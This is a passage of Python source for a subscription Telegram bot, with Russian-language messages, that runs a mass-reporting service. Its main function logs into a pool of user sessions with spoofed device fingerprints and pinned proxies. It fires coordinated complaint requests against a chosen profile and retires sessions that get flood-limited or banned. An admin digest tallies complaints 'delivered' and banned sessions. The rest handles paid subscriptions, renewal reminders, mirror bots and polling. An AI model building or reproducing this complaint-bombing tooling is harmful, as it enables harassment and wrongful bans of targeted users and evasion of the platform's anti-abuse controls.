    """Scout the category tree once; returns (other, misc, entity_ref)."""
    peer, ref = await _peer_for(client, target, fallback)
    other = await _profile_find_option(client, peer, "другое", "other")
    if other is None:
        return None, None, ref
    misc = await _profile_find_option(client, peer, "прочее", "misc", other)
    return other, misc, ref


async def fire_profile_reports(target: str, comment: str = "") -> dict:
    """Profile complaint: 3-step option probe + final text, ONE per session."""
    from telethon.errors import FloodWaitError
    from telethon.tl.functions.messages import ReportRequest

    ledger = _ledger_load()
    sessions = []
    skipped = []
    for s in load_sessions():
        if s.stem in REPORT_EXCLUDE_POOL:
            continue
        ok, why = session_usable(s.stem, ledger)
        (sessions if ok else skipped).append((s, why))
    pool = [s for s, _ in sessions]
    proxies = load_pin_proxies()
    results = {"ok": 0, "fail": 0, "total": len(pool), "details": []}
    if not pool:
        await push_send_log("Report (профиль)", ["❌ нет доступных сессий"])
        return results

    # scout the option tree on up to 3 sessions: one limited account that
    # cannot resolve usernames must not kill the whole run
    other = misc = None
    entity_ref = None
    for scout in pool[:3]:
        try:
            async with _session_lock(scout):
                fp = session_fingerprint(scout.stem)
                client = TelegramClient(
                    str(scout.with_suffix("")), fp["api_id"], fp["api_hash"],
                    proxy=pin_for_session(scout.stem, proxies),
                    device_model=fp["device"],
                    system_version=fp["system_version"],
                    app_version=fp["app_version"], lang_code=fp["lang_code"])
                try:
                    await _connect_safe(client)
                    if not await client.is_user_authorized():
                        raise RuntimeError("scout not authorized")
                    other, misc, entity_ref = await _profile_options(client,
                                                                     target)
                finally:
                    await client.disconnect()
        except Exception as e:
            log.warning("profile scout failed on %s: %s", scout.stem, e)
            continue
        if other is not None:
            break
    if other is None:
        await push_send_log("Report (профиль)", [
            f"🎯 <code>{html_mod.escape(str(target))}</code>",
            "❌ дерево категорий не получено — отправка не выполнена"])
        return {"ok": 0, "fail": len(pool), "total": len(pool),
                "details": [{"name": s.stem, "proxy": "direct", "ok": False,
                             "err": "option scout failed"} for s in pool]}

    async def one(sess: Path):
        name = sess.stem
        proxy = pin_for_session(name, proxies)
        px = proxy[1] if proxy else "direct"
        try:
            async with _session_lock(sess):
                fp = session_fingerprint(name)
                client = TelegramClient(
                    str(sess.with_suffix("")), fp["api_id"], fp["api_hash"],
                    proxy=proxy, device_model=fp["device"],
                    system_version=fp["system_version"],
                    app_version=fp["app_version"], lang_code=fp["lang_code"])
                try:
                    await _connect_safe(client)
                    if not await client.is_user_authorized():
                        return name, px, False, "not authorized"
                    peer, _ref = await _peer_for(client, target, entity_ref)
                    await client(ReportRequest(
                        peer=peer, id=[], option=b'', message=''))
                    await client(ReportRequest(
                        peer=peer, id=[], option=other, message=''))
                    if misc and misc != other:
                        await client(ReportRequest(
                            peer=peer, id=[], option=misc, message=''))
                    await client(ReportRequest(
                        peer=peer, id=[], option=misc or other,
                        message=PROFILE_REPORT_TEXT))
                    _ledger_bump(name)
                    return name, px, True, ""
                finally:
                    await client.disconnect()
        except FloodWaitError as e:
            _session_punish(name, str(e), "flood")
            return name, px, False, f"flood_{e.seconds}s"
        except Exception as e:
            verdict = _classify_report_error(e)
            if verdict == "dead":
                _session_punish(name, str(e), "dead")
            elif verdict == "flood":
                _session_punish(name, str(e), "flood")
            return name, px, False, f"{type(e).__name__}: {e}"

    outs = []
    for i in range(0, len(pool), PROFILE_BATCH):
        outs += await asyncio.gather(*[one(s) for s in pool[i:i + PROFILE_BATCH]])
        if i + PROFILE_BATCH < len(pool):
            await asyncio.sleep(random.uniform(0.5, 1.0))

    real_rows = []
    for name, px, ok, err in outs:
        results["ok" if ok else "fail"] += 1
        results["details"].append({"name": name, "proxy": px,
                                   "ok": ok, "err": err})
        line = ("✅ " if ok else "❌ ") + html_mod.escape(name) + " | " + px
        if err:
            line += " | " + html_mod.escape(err)
        real_rows.append(line)
    for s, why in skipped:
        real_rows.append(f"⏭ {html_mod.escape(s.stem)} — {why}")
    await push_send_log("Report (профиль)", [
        f"🎯 <code>{html_mod.escape(str(target))}</code>",
        f"✉️ {results['ok']}/{results['total']} доставлено · "
        "Другое → Прочее → текст"]
        + real_rows)
    return results


# Stateless fallbacks: if an inline button arrives with a stale/missing FSM
# state, route it by callback_data instead of silently ignoring the press.
@router.callback_query(F.data.startswith("tier:"))
async def fb_tier(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Report.tier)
    await got_tier(cb, state)


@router.callback_query(F.data.startswith("method:"))
async def fb_method(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Report.method)
    await got_method(cb, state)


@router.callback_query(F.data.startswith("confirm:"))
async def fb_confirm(cb: CallbackQuery, state: FSMContext):
    if not (await state.get_data()).get("target"):
        await cb.answer("Нажми «Запуск» заново", show_alert=True)
        return
    await state.set_state(Report.confirm)
    await got_confirm(cb, state)


# ── chat milestones: every 100th written message wins a day ──
MILESTONE_CHAT_ID = int(os.getenv("MILESTONE_CHAT_ID") or "-1003978469714")
MILESTONE_EVERY = int(os.getenv("MILESTONE_EVERY") or "100")
MILESTONE_DAYS = int(os.getenv("MILESTONE_DAYS") or "1")
MILESTONE_FILE = Path(__file__).parent / "milestones.json"


def _milestones_load() -> dict:
    try:
        return json.loads(MILESTONE_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}


def _milestones_save(data: dict) -> None:
    try:
        tmp = MILESTONE_FILE.with_suffix(".tmp")
        tmp.write_text(json.dumps(data, ensure_ascii=False, indent=2),
                       encoding="utf-8")
        tmp.replace(MILESTONE_FILE)
    except Exception as e:
        log.warning("milestones save: %s", e)


def milestone_text(user, until: str) -> str:
    name = html_mod.escape(user.full_name or user.username or str(user.id))
    who = f'<a href="tg://user?id={user.id}">{name}</a>'
    return (bq(f"<b>{NAME}</b>  🎉")
            + f"\n\n🎉 {who}, у тебя теперь есть подписка "
            + f"на <b>{MILESTONE_DAYS} день</b>!\n"
            + f"⏳ Активна до: <b>{until}</b>")


async def _milestone_tick(msg: Message) -> None:
    """Count one written message; grant and announce on every 100th."""
    user = msg.from_user
    if not user or user.is_bot or not (msg.text or msg.caption):
        return
    data = _milestones_load()
    rec = data.setdefault(str(msg.chat.id), {"count": 0})
    rec["count"] = int(rec.get("count") or 0) + 1
    n = rec["count"]
    _milestones_save(data)
    if n % MILESTONE_EVERY:
        return
    state, until = grant_sub_days(user.id, MILESTONE_DAYS, "chat milestone")
    if state == "forever":
        until = "навсегда"
    log.info("milestone %s in %s: %s", n, msg.chat.id, user.id)
    try:
        await msg.bot.send_message(
            msg.chat.id, _cx(milestone_text(user, until)),
            parse_mode=ParseMode.HTML)
    except Exception as e:
        log.warning("milestone announce: %s", e)
    # a restart resumes from the boundary: no double grant, no drift
    commit_file_to_repo("milestones.json", "milestones update")


class _Milestones:
    """Watches one chat and rewards every 100th written message."""

    async def __call__(self, handler, event, data):
        try:
            msg = getattr(event, "message", None)
            if msg and msg.chat and msg.chat.id == MILESTONE_CHAT_ID:
                await _milestone_tick(msg)
        except Exception as e:
            log.warning("milestone: %s", e)
        return await handler(event, data)


class _SlowUpdate:
    """Log any update that holds the (sequential) update queue too long."""

    def __init__(self):
        self.t0 = 0.0

    async def __call__(self, handler, event, data):
        t0 = time.perf_counter()
        try:
            return await handler(event, data)
        finally:
            dt = (time.perf_counter() - t0) * 1000
            if dt > 1500:
                log.warning("slow update %.0f ms (%s)", dt,
                            type(event).__name__)


async def _mirror_child_loop(dp) -> None:
    """Serve mirror users with the mirror's own token.

    Same files, same handlers, no background loops: the watchdog, the star
    grant loop and the transplant worker must run exactly once per pool, and
    that is the main process."""
    global _BOT
    log.info("mirror child %s: own token, shared files, no background loops", MIRROR_ID)
    try:
        loop = asyncio.get_running_loop()
        for sig in (signal.SIGTERM, signal.SIGINT):
            # graceful stop: polling is closed before the process dies, so a
            # restart does not leave Telegram holding the old getUpdates slot
            loop.add_signal_handler(
                sig, lambda: asyncio.ensure_future(dp.stop_polling()))
    except (NotImplementedError, AttributeError, RuntimeError):
        pass
    while True:
        bot = Bot(token=BOT_TOKEN)
        _BOT = bot
        asyncio.create_task(_remember_bot_username(bot))
        try:
            store.init(bot, BOT_TOKEN)
            await dp.start_polling(bot)
            break
        except TelegramNetworkError as e:
            log.error("mirror network down: %s — retry in 5s", e)
        except Exception as e:
            log.error("mirror polling crashed: %s — retry in 5s", e)
        try:
            await bot.session.close()
        except Exception:
            pass
        await asyncio.sleep(5)


# ── renewal nudge + daily boss digest ────────────────────
DIGEST_STATE_FILE = Path(__file__).parent / "digest_state.json"
_DEAD_HINTS = ("deactivated", "userdeactivated", "sessionrevoked",
               "sessionexpired", "authkeyunregistered")


async def _sub_reminder_pass() -> None:
    """One sweep of subs.json. Marker lives in the file, so a restart cannot
    repeat a nudge, and a new deadline resets it."""
    now = time.time()
    subs = load_subs()
    changed = False
    for uid_s, rec in subs.items():
        if not str(uid_s).isdigit() or not isinstance(rec, dict):
            continue
        if rec.get("forever") or rec.get("premium"):
            continue
        until = float(rec.get("until") or 0)
        left = until - now
        if left <= 0 or left > SUB_REMIND_WINDOW:
            continue
        if rec.get("remind_key") != until:
            rec["remind_key"] = until
            rec["remind_tries"] = 0
            changed = True
        if (rec.get("reminded_for") == until
                or int(rec.get("remind_tries") or 0) >= 3):
            continue
        uid = int(uid_s)
        rows = []
        for pk in ("d7", "d1"):
            pl = SUB_PLANS[pk]
            link = await arch_star_link(pk, uid)
            if link:
                rows.append([_btn(
                    text=f"{PLAN_EMOJI[pk]} {pl['label']} — "
                         f"{STARS_PRICES[pk]} ⭐",
                    url=link)])
        if not rows:
            continue
        until_txt = datetime.fromtimestamp(until, _MSK).strftime("%d.%m.%Y %H:%M")
        text = (bq(f"<b>{NAME}</b>  ·  ⏳ Подписка заканчивается")
                + f"\n\nАктивна до <b>{until_txt}</b> (МСК)."
                + "\nПродли звёздами — доступ не прервётся:")
        ok = await send_main(uid, _cx(text), parse_mode=ParseMode.HTML,
                             reply_markup=InlineKeyboardMarkup(
                                 inline_keyboard=rows))
        if ok:
            rec["reminded_for"] = until
        else:
            rec["remind_tries"] = int(rec.get("remind_tries") or 0) + 1
        changed = True
    if changed:
        save_subs(subs)


async def sub_reminder_loop() -> None:
    """One DM a day before expiry with the same XTR invoices the menu uses."""
    await asyncio.sleep(30)
    while True:
        try:
            await _sub_reminder_pass()
        except asyncio.CancelledError:
            raise
        except Exception as e:
            log.warning("sub reminder loop: %s", e)
        await asyncio.sleep(SUB_REMIND_STEP)


def _admin_digest_text(day: str) -> str:
    """Yesterday's scoreboard from the stats we actually record: blasts,
    wins, number of people, banned sessions, live subscriptions."""
    try:
        stats = json.loads(USER_STATS_FILE.read_text(encoding="utf-8"))
    except Exception:
        stats = {}
    blasts = wins = users = 0
    for uid_s, rec in stats.items():
        if not str(uid_s).isdigit() or not isinstance(rec, dict):
            continue
        if rec.get("day") != day:
            continue
        n = int(rec.get("day_blasts") or 0)
        if not n:
            continue
        blasts += n
        wins += int(rec.get("day_wins") or 0)
        users += 1
    try:
        led = json.loads(REPORT_LEDGER_FILE.read_text(encoding="utf-8"))
    except Exception:
        led = {}
    dead = 0
    for rec in led.values():
        why = str((rec or {}).get("last_rest_reason") or "").lower()
        if any(h in why for h in _DEAD_HINTS):
            dead += 1
    live = 0
    for uid_s, rec in load_subs().items():
        if not str(uid_s).isdigit() or not isinstance(rec, dict):
            continue
        try:
            if rec.get("forever") or float(rec.get("until") or 0) > time.time():
                live += 1
        except (TypeError, ValueError):
            pass
    return (bq(f"<b>{NAME}</b>  ·  \U0001f4ca Сводка за {day}")
            + f"\n\n\U0001f4e4 Жалоб запущено: <b>{blasts}</b>"
            + f"\n\U0001f7e2 Доставлено: <b>{wins}</b>"
            + f"\n\U0001f534 Не зашло: <b>{blasts - wins}</b>"
            + f"\n\U0001f465 Жалобщиков: <b>{users}</b>"
            + f"\n\U0001f6a8 Сессий в бане: <b>{dead}</b>"
            + f"\n\U0001f4c5 Подписок активно: <b>{live}</b>")


async def _admin_digest_pass() -> None:
    """00:00–00:30 MSK only: yesterday's scoreboard to the boss, once."""
    now = datetime.now(_MSK)
    if not (now.hour == 0 and now.minute < 30 and ADMIN_ID):
        return
    day = _msk_day(-1)
    try:
        state = json.loads(DIGEST_STATE_FILE.read_text(encoding="utf-8"))
    except Exception:
        state = {}
    if state.get("last") == day:
        return
    ok = await send_main(int(ADMIN_ID), _cx(_admin_digest_text(day)),
                         parse_mode=ParseMode.HTML)
    if ok:
        _atomic_write_text(DIGEST_STATE_FILE, json.dumps({"last": day}))
        commit_file_to_repo("digest_state.json", f"digest {day}", cooldown=0)


async def admin_digest_loop() -> None:
    """Checks every 5 minutes, sends only in the midnight MSK window."""
    await asyncio.sleep(20)
    while True:
        try:
            await _admin_digest_pass()
        except asyncio.CancelledError:
            raise
        except Exception as e:
            log.warning("admin digest loop: %s", e)
        await asyncio.sleep(300)


async def main():
    if not BOT_TOKEN:
        log.error("BOT_TOKEN missing")
        return
    if ARCH_CASHIER:
        await cashier_main()
        return
    dp = Dispatcher(storage=MemoryStorage() if MIRROR_CHILD else PersistStorage())
    globals()["_DP"] = dp
    dp.include_router(router)
    # ── maintenance gate: boss only, everyone else gets the notice ──────
    dp.update.outer_middleware(_make_maintenance_gate())
    dp.update.outer_middleware(_SlowUpdate())
    dp.update.outer_middleware(_Milestones())
    global _GHOST_ALIVE, _PAID_ALIVE
    _GHOST_ALIVE = await ghost_probe()
    if not _GHOST_ALIVE:
        _paid = _read_paid_file()
        _PAID_ALIVE = await proxy_probe(_paid[0]) if _paid else False
    log.info("proxy pool: ghost=%s paid=%s free=%d",
             "ok" if _GHOST_ALIVE else "down",
             {None: "n/a", True: "ok", False: "down"}[_PAID_ALIVE],
             len(load_proxies()))
    n = len(load_sessions())
    p = len(load_proxies())
    log.info("%s starting... sessions=%d proxies=%d paid=%d",
             NAME, n, p, len(load_paid_proxies()))

    if MIRROR_CHILD:
        await _mirror_child_loop(dp)
        return


    # paid static proxies are the pin pool now \u2014 the free farm stays FROZEN
    # (proxies.txt kept as fallback; harvesting only via method-test.yml)
    log.info("paid proxies: %d | free fallback: %d",
             len(load_paid_proxies()), len(load_proxies()))

    # mirror sub-bots: real child processes, restarted and supervised here
    if not MIRROR_CHILD:
        try:
            import mirror
            # hook first: spawn_all can touch the registry (restart counters)
            # and a write before the hook is set never reaches the repo
            mirror.set_persist_hook(commit_file_to_repo)
            started = mirror.spawn_all()
            log.info("mirror supervisor: %d/%d running", started,
                     len(mirror.all_mirrors()))
            asyncio.create_task(mirror.supervise())
        except Exception as e:
            log.warning("mirror supervisor unavailable: %s", e)

    # retry the whole polling loop on network hiccups
    global _BOT, _BOT_STARTED
    _BOT_STARTED = time.time()
    while True:
        bot = Bot(token=BOT_TOKEN)
        _BOT = bot
        asyncio.create_task(_remember_bot_username(bot))
        try:
            # canonical data store: users/subs restored from Telegram
            store.init(bot, BOT_TOKEN)
            await store.bootstrap({"users": USERS_FILE, "subs": SUBS_FILE})
            # reconcile grants that died between activate_plan and the push
            if not globals().get("_subs_audit_done"):
                globals()["_subs_audit_done"] = True
                try:
                    _fx = await subs_audit(repair=True)
                    if _fx:
                        log.info("subs audit on boot: %d fixes", len(_fx))
                        asyncio.create_task(
                            push_send_log("Аудит подписок", _fx[:40]))
                except Exception as e:
                    log.warning("subs audit on boot: %s", e)
                try:
                    _revoked = subs_revoke_expired()
                    if _revoked:
                        asyncio.create_task(push_send_log(
                            "Отзыв истёкших подписок",
                            [f"🔻 premium снят с истёкших: {len(_revoked)}"]))
                except Exception as e:
                    log.warning("subs revoke on boot: %s", e)
            if not globals().get("_db_rec_started"):
                globals()["_db_rec_started"] = True
                asyncio.create_task(db_reconcile_loop())
            if not globals().get("_ct_poller_started"):
                globals()["_ct_poller_started"] = True
                asyncio.create_task(ct_poller_loop(bot))
            if not globals().get("_hb_started"):
                globals()["_hb_started"] = True
                logging.getLogger().addHandler(_ErrCounter())
                asyncio.create_task(hb_loop(bot))
            if not globals().get("_watch_started"):
                globals()["_watch_started"] = True
                asyncio.create_task(watch_loop())
            if not globals().get("_transplant_started"):
                globals()["_transplant_started"] = True
                asyncio.create_task(transplant_loop())
            if not globals().get("_stars_started"):
                globals()["_stars_started"] = True
                asyncio.create_task(star_tx_grant_loop())
            if not globals().get("_chan_started"):
                globals()["_chan_started"] = True
                asyncio.create_task(resolve_invite_channel())
                asyncio.create_task(resolve_main_invite())
            if not globals().get("_ghost_hc_started"):
                globals()["_ghost_hc_started"] = True
                asyncio.create_task(ghost_health_loop())
            if not globals().get("_sub_remind_started"):
                globals()["_sub_remind_started"] = True
                asyncio.create_task(sub_reminder_loop())
            if not globals().get("_digest_started"):
                globals()["_digest_started"] = True
                asyncio.create_task(admin_digest_loop())
            # one-time bridge: v32-era flow states live in the store
            # doc; the carrier is the repo file now — pull the doc
            # (read-only fetch, no chat writes) when the file is missing
            # or holds no entries
            try:
                _need = True
                try:
                    if FSM_FILE.exists():
                        _need = not json.loads(
                            FSM_FILE.read_text(encoding="utf-8")
                        ).get("entries")
                except Exception:
                    _need = True
                _txt = ""
                if _need:
                    _fid = (store._INDEX.get("fsm") or {}).get("file_id")
                    if _fid:
                        _txt = await store._tg_read("fsm", _fid) or ""
                if _txt:
                            FSM_FILE.write_text(_txt, encoding="utf-8")
                            commit_file_to_repo("fsm_state.json",
                                                "fsm restore from doc",
                                                cooldown=0)
                            log.info("fsm: bridged flow states from store doc")
            except Exception as e:
                log.warning("fsm bridge failed: %s", e)
            fsm_restore(bot)
            await dp.start_polling(bot)
            break
        except TelegramNetworkError as e:
            log.error("network down: %s — retrying in 5s", e)
            try:
                await bot.session.close()
            except Exception:
                pass
            await asyncio.sleep(5)
        except Exception as e:
            log.error("polling crashed: %s — retrying in 5s", e)
            try:
                await bot.session.close()
            except Exception:
                pass
            await asyncio.sleep(5)


if __name__ == "__main__":
    asyncio.run(main())
